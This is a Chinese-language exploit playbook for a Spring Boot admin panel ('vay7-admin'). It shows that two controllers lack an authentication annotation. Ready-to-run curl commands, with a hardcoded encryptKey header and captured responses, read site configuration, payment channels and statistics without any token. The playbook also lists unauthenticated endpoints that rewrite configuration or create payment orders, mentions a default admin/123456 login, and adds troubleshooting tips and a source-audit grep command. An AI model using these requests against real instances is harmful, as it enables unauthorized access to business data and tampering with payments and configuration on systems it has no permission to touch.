# vay7-admin /api/config/** 与 /api/home/** 缺鉴权注解 → 零 token 非预期读写（:8895）

## 0. 前置
- 目标：`http://<IP>:8895/vay7-admin`（Spring Boot，独立端口，明文 HTTP，裸 IP 直连，无需 Host/SNI）
- **不需要账号、不需要 token、不需要先登录**（与「登录口默认弱口令」是两条独立入口）
- 有源码更佳（能确认注解缺失范围），无源码也可直接打请求
- 本机有系统代理必须 `curl --noproxy '*'`，否则代理挑战页会造出假 200 / 假 JSON
- 请求头带 `Content-Type: application/json`，另建议带前端硬编码头 `encryptKey: 0123456789abcdef`（同族实例实测值；不同版本可能变，从前端 JS 里取）

## 1. 根因（源码级判据）
```
vay7_vay7-admin/src/main/java/com/vay7/admin/controller/ConfigInfoController.java   # 全部方法无 @CheckTokenAnnotation
vay7_vay7-admin/src/main/java/com/vay7/admin/controller/HomePageController.java     # 同上
interceptor/AuthorizationInterceptor.java:62                                        # 仅对带 @CheckTokenAnnotation 的方法校验 token
```
→ 鉴权是「注解驱动」的：**没打注解 = 完全不校验**，不是白名单也不是全局放行。
与同实例 `/api/base/v1/upload-file`、`/api/commodity/v1/list`（都带注解）形成对照。

## 2. 只读未授权（已实测，全部 200 + 真实业务数据）

```bash
B=http://<IP>:8895/vay7-admin
H='-H Content-Type:application/json -H encryptKey:0123456789abcdef'

# 2.1 站点主配置
curl -sS --noproxy '*' $H -X POST $B/api/config/v1/get-config -d '{"languageType":0}'
# → 200 {"code":200,"msg":"成功！","data":{"id":null,"configValue":"?Contact to customer service\n?Use iCloud to do payment ...",...}}

# 2.2 按钮开关
curl -sS --noproxy '*' $H -X POST $B/api/config/v1/get-button -d '{}'
# → 200 {"code":200,"data":{"configValue":"0"}}

# 2.3 支付通道清单
curl -sS --noproxy '*' $H -X POST $B/api/config/v1/pay-type -d '{}'
# → 200 {"code":200,"data":[{"code":1,"name":"BankCard"},{"code":2,"name":"MoMo"}]}

# 2.4 按 id 取指定配置（userId 传任意值即可，服务端不校验）
curl -sS --noproxy '*' $H -X POST $B/api/config/v1/get-by-id -d '{"userId":"任意","id":1}'
# → 200 {"code":200,"data":{"id":1,"configValue":"?HỖ TRỢ VAY VỐN QUA ICLOUD..."}}

# 2.5 运营统计（访问量/客户数等）
curl -sS --noproxy '*' $H -X POST $B/api/home/v1/showData \
  -d '{"startTime":"2024-01-01","endTime":"2026-11-19"}'
# → 200 {"code":200,"data":{"webSiteVisitCount":57,"commodityVisitCount":20,"commodityConsultCount":0,
#                           "repaymentVisitCount":0,"customerVisitCount":9}}
```

**判据**：HTTP 200 且 body `code=200`、`data` 内含真实配置文本/通道名/统计数字。
若 `data` 为空数组或 null，先确认实例是否 dev profile、配置表是否有数据，不要直接判否。

## 3. 写通道（同控制器，同样无注解 —— 仅源码判定，未执行）
| 接口 | 请求体 | 语义 |
|---|---|---|
| `POST /api/config/v1/update` | `{"id":1,"value":"x"}`（ConfigUpdateRequest: id+value） | 改写站点配置 |
| `POST /api/config/v1/back-money` | 支付订单参数 | 创建支付订单（资金动作） |

写验证原则：先用不存在/无效的 id 做无副作用探测；`back-money` 属资金动作，**不要在生产实例上实际提交**，只能以源码注解缺失作为判定依据。

## 4. 负控（必做，防"全局裸奔"误判）
```bash
curl -sS --noproxy '*' $H -X POST $B/api/commodity/v1/list -d '{"pageNum":1,"pageSize":1}'
curl -sS --noproxy '*' $H -X POST $B/api/base/v1/upload-file -d '{}'
# → 无 token 时被拦截（缺认证/登录过期），说明 /api/config/**、/api/home/** 的 200 是注解缺失导致
```

## 5. 影响与定性
- 非预期获取站点配置（客服文案、支付通道、业务开关）与运营统计 → info-leak
- 同一控制器写接口缺同一层鉴权 → 非预期改写配置 / 创建支付订单（Critical 潜力，取决于是否真的可写）
- 与「登录口默认弱口令 admin/123456 → JWT 接管」相互独立：即使口令被改、IP 白名单开启，本路径仍可能直通

## 6. 失败排查
| 现象 | 原因 |
|---|---|
| 返回 HTML / 假 200 | 走了系统代理，加 `--noproxy '*'` |
| 4xx「解密失败/参数错误」 | 少了 `Content-Type: application/json` 或 `encryptKey` 头不对（从前端 JS 取最新值） |
| 404 | context path 不是 `/vay7-admin`，或版本不同该接口未发布 |
| 单个接口 401 但别的 200 | 说明该接口确实带注解，属正常鉴权，不是漏洞 |
| `4102 未添加IP白名单` | 该类拦截若按全局生效则本路径也会被挡；本实例未开 |

## 7. 审计要点（可迁移）
拿到源码后一条命令定位整类问题：
```bash
grep -rn "class .*Controller" --include=*.java src/ | cut -d: -f1 | sort -u | \
  xargs -I{} sh -c 'grep -q "CheckTokenAnnotation" {} || echo "NO-ANNOTATION: {}"'
```
再对照拦截器实现确认「无注解=放行」，然后把无注解控制器里的 `update/delete/add/save/back-*/pay*` 方法列为高危写面。